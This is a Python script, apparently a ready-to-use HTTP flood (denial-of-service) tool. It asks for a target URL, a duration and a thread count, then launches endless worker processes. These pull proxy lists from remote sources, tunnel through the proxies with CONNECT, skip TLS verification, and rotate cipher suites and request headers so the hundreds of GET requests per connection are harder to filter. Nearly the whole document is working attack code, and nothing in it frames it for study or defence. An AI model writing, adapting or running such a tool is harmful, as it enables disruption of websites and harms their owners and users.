# xD ~NguyenDangTrinh

import urllib.parse as url
import http.client as http
import ssl
import socket
import multiprocessing
import random
import os
import sys
import time
import threading
import json
import requests

cplist = [
    "ECDHE-RSA-AES256-SHA:RC4-SHA:RC4:HIGH:!MD5:!aNULL:!EDH:!AESGCM",
    "ECDHE-RSA-AES256-SHA:AES256-SHA:HIGH:!AESGCM:!CAMELLIA:!3DES:!EDH",
    "AESGCM+EECDH:AESGCM+EDH:!SHA1:!DSS:!DSA:!ECDSA:!aNULL",
    "EECDH+CHACHA20:EECDH+AES128:RSA+AES128:EECDH+AES256:RSA+AES256:EECDH+3DES:RSA+3DES:!MD5",
    "HIGH:!aNULL:!eNULL:!LOW:!ADH:!RC4:!3DES:!MD5:!EXP:!PSK:!SRP:!DSS",
    "ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-AES256-GCM-SHA384:DHE-RSA-AES128-GCM-SHA256:kEDH+AESGCM:ECDHE-RSA-AES128-SHA256:ECDHE-ECDSA-AES128-SHA256:ECDHE-RSA-AES128-SHA:ECDHE-ECDSA-AES128-SHA:ECDHE-RSA-AES256-SHA384:ECDHE-ECDSA-AES256-SHA384:ECDHE-RSA-AES256-SHA:ECDHE-ECDSA-AES256-SHA:DHE-RSA-AES128-SHA256:DHE-RSA-AES128-SHA:DHE-RSA-AES256-SHA256:DHE-RSA-AES256-SHA:!aNULL:!eNULL:!EXPORT:!DSS:!DES:!RC4:!3DES:!MD5:!PSK"
]

accept_header = [
    'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
    'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8',
    'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
    'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3'
]

lang_header = [
    'he-IL,he;q=0.9,en-US;q=0.8,en;q=0.7',
    'fr-CH, fr;q=0.9, en;q=0.8, de;q=0.7, *;q=0.5',
    'en-US,en;q=0.5',
    'en-US,en;q=0.9',
    'de-CH;q=0.7',
    'da, en-gb;q=0.8, en;q=0.7',
    'cs;q=0.5'
]

encoding_header = [
    'deflate, gzip;q=1.0, *;q=0.5',
    'gzip, deflate, br',
    '*'
]

control_header = [
    'no-cache',
    'no-store',
    'no-transform',
    'only-if-cached',
    'max-age=0'
]

ignoreNames = ['RequestError', 'StatusCodeError', 'CaptchaError', 'CloudflareError', 'ParseError', 'ParserError']
ignoreCodes = ['SELF_SIGNED_CERT_IN_CHAIN', 'ECONNRESET', 'ERR_ASSERTION', 'ECONNREFUSED', 'EPIPE', 'EHOSTUNREACH', 'ETIMEDOUT', 'ESOCKETTIMEDOUT', 'EPROTO']

def accept():
    return random.choice(accept_header)

def lang():
    return random.choice(lang_header)

def encoding():
    return random.choice(encoding_header)

def controling():
    return random.choice(control_header)

def cipher():
    return random.choice(cplist)

def load_proxies_from_json(file_path):
    proxies_list = []
    try:
        with open(file_path, "r") as f:
            data = json.load(f)
            for proxy_source in data.get("Proxies", []):
                url_api = proxy_source.get("url")
                timeout = proxy_source.get("timeout", 5)
                try:
                    response = requests.get(url_api, timeout=timeout)
                    if response.status_code == 200:
                        proxies_text = response.text.strip().split('\n')
                        proxies_list.extend([p.strip() for p in proxies_text if p.strip()])
                except:
                    continue
    except:
        pass
    return proxies_list

proxys = load_proxies_from_json("url.json")

def proxyr():
    return random.choice(proxys)

def flood(target):
    parsed = url.urlparse(target)
    uas = "Mozilla/5.0"
    cipper = cipher()
    proxy = proxyr().split(":")
    header = {
        ":path": parsed.path if parsed.path else "/",
        "X-Forwarded-For": proxy[0],
        "X-Forwarded-Host": proxy[0],
        ":method": "GET",
        "User-agent": uas,
        "Origin": target,
        "Accept": accept(),
        "Accept-Encoding": encoding(),
        "Accept-Language": lang(),
        "Cache-Control": controling(),
    }

    try:
        sock = socket.create_connection((proxy[0], int(proxy[1])))
        connect_request = f"CONNECT {parsed.hostname}:443 HTTP/1.1\r\nHost: {parsed.hostname}\r\nProxy-Connection: Keep-Alive\r\nConnection: Keep-Alive\r\n\r\n"
        sock.sendall(connect_request.encode())
        response = sock.recv(4096)

        context = ssl.create_default_context()
        context.set_ciphers(cipper)
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE
        tls_sock = context.wrap_socket(sock, server_hostname=parsed.hostname)

        for _ in range(120):
            try:
                tls_sock.sendall(f"GET {parsed.path if parsed.path else '/'} HTTP/2\r\nHost: {parsed.hostname}\r\nUser-Agent: {uas}\r\nAccept: {accept()}\r\nAccept-Encoding: {encoding()}\r\nAccept-Language: {lang()}\r\nCache-Control: {controling()}\r\n\r\n".encode())
            except:
                break

        tls_sock.close()
    except:
        pass

def worker(target):
    while True:
        flood(target)

if __name__ == '__main__':
    target = input("url Target » : ").strip()
    duration = input("Time » : ").strip()
    threads = input("Threads » : ").strip()

    if not target.startswith("http"):
        print("Link For HTTP/HTTPS")
        sys.exit(1)

    try:
        duration = int(duration)
        threads = int(threads)
    except ValueError:
        print("❌ تأكد أن المدة وعدد الـ Threads أرقام صحيحة")
        sys.exit(1)

    procs = []
    for _ in range(threads):
        p = multiprocessing.Process(target=worker, args=(target,))
        p.start()
        procs.append(p)

    time.sleep(duration)
    for p in procs:
        p.terminate()